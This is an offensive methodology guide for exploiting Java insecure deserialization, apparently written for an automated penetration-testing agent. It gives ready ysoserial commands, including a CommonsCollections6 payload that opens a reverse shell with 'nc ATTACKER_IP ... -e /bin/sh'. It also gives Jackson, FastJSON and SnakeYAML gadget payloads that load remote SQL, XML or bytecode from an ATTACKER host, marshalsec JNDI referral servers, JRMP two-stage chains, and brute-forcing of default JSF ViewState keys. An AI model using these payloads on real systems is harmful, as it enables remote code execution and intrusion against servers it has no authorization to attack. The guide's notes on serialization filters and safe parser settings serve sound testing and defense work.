# Insecure Deserialization — Java

Signature: `AC ED 00 05` / base64 `rO0` (or gzip-wrapped `H4sIAAAAAAAAAJ`); `Content-Type:
application/x-java-serialized-object`; stack traces naming `ObjectInputStream`.

## Raw Java serialization — ysoserial

Gadget choice depends on what's on the target's classpath (same tool and chain-selection logic as
`internal-methodology` → `skill_ref('internal-methodology', 'middleware')`):
```bash
java -jar /opt/tools/ysoserial/ysoserial.jar URLDNS 'http://COLLABORATOR_DOMAIN' > payload.bin   # no-RCE canary FIRST
# <LISTENER_PORT>: a port the harness allocated to you (assignment, or listener_request(purpose): shell / http / c2) — never a tool default
java -jar /opt/tools/ysoserial/ysoserial.jar CommonsCollections6 'nc ATTACKER_IP <LISTENER_PORT> -e /bin/sh' > payload.bin
java -jar /opt/tools/ysoserial/ysoserial.jar Jdk7u21 'touch /tmp/pwn' > payload.bin              # no external libs (JDK ≤7u21)
```
Base64-encode the output into the cookie/field/body identified during fingerprinting. **`URLDNS` fires a DNS lookup regardless of which gadget libraries are present**: use it first as a low-noise existence check before a command-execution chain.

**Which gadget?** The RCE chain must match a library actually on the classpath: `CommonsCollections1/3/5/6/7` need `commons-collections:3.1`, `CommonsCollections2/4` need `commons-collections4:4.0`, `Groovy1`, `Spring1-2`, `ROME`, `Hibernate1-2`, `C3P0`, `Clojure` need theirs, `Jdk7u21` needs none. Enumerate the classpath **blind** with **GadgetProbe** (brute-forces which library classes resolve via `URLDNS`-style DNS callbacks) instead of spraying. Burp extensions **Java Deserialization Scanner** and **Freddy** automate detection + chain selection; `SerializationDumper` inspects a captured stream. With no classpath visibility and no working blind probe, try the common Commons-Collections/Spring/Groovy chains first.

## The application's own classes

**Signal:** a leaked source or JAR shows a serializable class whose `readObject`/`readResolve` passes a field to SQL,
a file, a command or reflection.
**Test:** put the leaked JAR on the classpath, or declare the class with the same package, name, `serialVersionUID` and
fields (an `InvalidClassException` in the answer names the server's UID). Set that field to a probe (a `'` for SQL),
serialize, send it where the app's blob goes (`command -v javac`; missing → hand it back):
```java
// in main() of Make.java, beside data/Item.java rebuilt from the leak
try (var o = new java.io.ObjectOutputStream(java.util.Base64.getEncoder().wrap(System.out))) {
    o.writeObject(new data.Item("'"));
}
```
**Proof:** the sink's own error or effect. A `ClassCastException` afterwards is expected: `readObject` has run. Take a
SQL error on with `skill_ref('web-injection-sqli')`.

## Jackson polymorphic deserialization (JSON, not raw serialization)

A separate sink: a `@class`/type-hint field lets the attacker name an arbitrary class to instantiate, so a JSON API with polymorphic typing (`enableDefaultTyping()` / `@JsonTypeInfo`) is exploitable without any `AC ED` blob. Confirm via a `MismatchedInputException` referencing `com.fasterxml.jackson.databind` on deliberately malformed JSON before a gadget payload. The highest-value gadgets are **JDBC-driver chains** that pull a remote SQL script — no gadget lib needed beyond a JDBC driver on the classpath:
```json
// CVE-2019-12384 — Logback + h2 RUNSCRIPT
[["ch.qos.logback.core.db.DriverManagerConnectionSource",{"url":"jdbc:h2:mem:;INIT=RUNSCRIPT FROM 'http://ATTACKER/inject.sql'"}]]
// CVE-2020-36180 — commons-dbcp2
[["org.apache.commons.dbcp2.cpdsadapter.DriverAdapterCPDS",{"url":"jdbc:h2:mem:;INIT=RUNSCRIPT FROM 'http://ATTACKER/exec.sql'"}]]
// CVE-2017-7525 — TemplatesImpl bytecode (transletBytecodes = base64 of a malicious class)
{"x":["com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl",{"transletBytecodes":["<B64_CLASS>"],"transletName":"a"}]}
// CVE-2017-17485 — Spring remote XML context
{"x":["org.springframework.context.support.FileSystemXmlApplicationContext","http://ATTACKER/spel.xml"]}
```
Other Jackson polymorphic RCE chains (CVE-2020-9548, same type-hint-to-gadget shape): check the gadget against the advisory. The same `@type`/type-hint shape applies to **FastJSON** (`@type`) and **XStream**.

## Other JVM serialization formats — marshalsec & SnakeYAML

`ysoserial` covers native `ObjectInputStream`; **marshalsec** (not in the image: operator-provisioned) covers the rest — Hessian/Burlap, Kryo,
JsonIO, XStream, SnakeYAML, YAMLBeans, Castor, BlazeDS AMF — and stands up a rogue JNDI referral
server for the class-load path:
```bash
java -cp marshalsec.jar marshalsec.JsonIO Groovy 'cmd' '/c' 'calc'
# LDAP referral on <LISTENER_PORT>; the class is served from a second port booked with listener_request("http")
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer 'http://ATTACKER:<HTTP_LISTENER_PORT>/#Exploit' <LISTENER_PORT>   # JNDI ref → remote class
```
**SnakeYAML** instantiates arbitrary classes from a YAML tag → a `ScriptEngineManager`
`URLClassLoader` loads attacker bytecode:
```yaml
!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://ATTACKER/"]]]]
```
Detect SnakeYAML by a stack trace naming `org.yaml.snakeyaml`; a live sink means `yaml.load()` on the **default `Constructor`** — **UNSAFE in every pre-2.0 version** (arbitrary class instantiation, CVE-2022-1471). `SafeConstructor` must be passed explicitly; only SnakeYAML ≥2.0 made it the default. A stack trace showing the default constructor IS the finding, not a false alarm.

## JSF ViewState

If a Java middleware app exposes `javax.faces.ViewState` as a hidden form field with client-side state
saving (`javax.faces.STATE_SAVING_METHOD=client`) and **no MAC/encryption**, it's a directly
forgeable ysoserial payload. When state *is* encrypted/MAC'd, MyFaces/Mojarra defaults are weak:
MyFaces ships documented default secrets for AES/DES/Blowfish (HMAC-SHA1 for the MAC), and
sample secrets are widely reused (e.g. base64 `NzY1NDMyMTA=`); `jexboss` and `InYourFace`
brute the default keys, after which the ViewState is a normal ysoserial payload. Network-delivery context for the same sink (RMI/app-server exposure): `skill_ref('internal-methodology', 'middleware')`.

## Gadget inventory, JRMP, filters and library-specific JSON

- **Inventory**: `java -jar /opt/tools/ysoserial/ysoserial.jar` with no arguments lists every payload with its required libraries (the dependency column is the selection key); use GadgetProbe results to filter to chains whose dependency resolves. `URLDNS` needs no deps (DNS only).
- **`JRMPListener` / `JRMPClient`** (two-stage when a chain is blocked by a filter or size limit): `JRMPClient` makes the target connect out to your JRMP listener, which then returns a second serialized payload: `java -cp ysoserial.jar ysoserial.exploit.JRMPListener <LISTENER_PORT> <ChainName> '<harmless-marker-command>'`. The target's outbound connection is itself the confirmation; the listener runs on a harness-allocated port. Two-stage chains are an RCE chain once the second payload carries a command, so the same gate applies.
- **Serialization filters block most chains on modern JDKs**: JEP 290 (8u121+) and later `jdk.serialFilter` / `ObjectInputFilter` allow-lists reject unlisted classes (`InvalidClassException: filter status: REJECTED` is the evidence that the sink exists and a filter is active — record the rejected class name, it tells you what the allow-list admits). JDK 17+ strong encapsulation also breaks gadgets that reflect into JDK internals (`TemplatesImpl` chains need `--add-opens`), so test chains for the JDK actually running (`java.version` from errors/headers/`/actuator/info`).
- **Jackson**: polymorphic typing is dangerous with `enableDefaultTyping()`/`@JsonTypeInfo(use = Id.CLASS)` and a missing `PolymorphicTypeValidator` (2.10+ introduced allow-lists). Evidence of a live sink is a `type id`/`MismatchedInputException` naming a class you sent; gadgets from the block above only work if the classes are on the classpath and not in Jackson's built-in deny-list for the version in use. **FastJSON**: `@type` auto-typing is controlled by `autoType`/`safeMode` (`ParserConfig.getGlobalInstance().setSafeMode(true)`); pre-1.2.68 and unpatched 1.2.x lines have known `checkAutoType` bypasses by version, so fingerprint the version (error text, `/actuator`, jar names) and map to its advisory; check DNS-canary gadgets first (`java.net.Inet4Address`/`java.net.URL` forms) before class-loading chains.
- **Detection on unknown formats**: other serializers share the shape (Hessian, Kryo with registration off, XStream without allow-list, JBoss Marshalling, Apache Dubbo/Flink/Spark RPC). XStream: a `<java.util.PriorityQueue>`/`<dynamic-proxy>` XML body; confirm with a DNS canary (`URLDNS`-equivalent) before anything else.
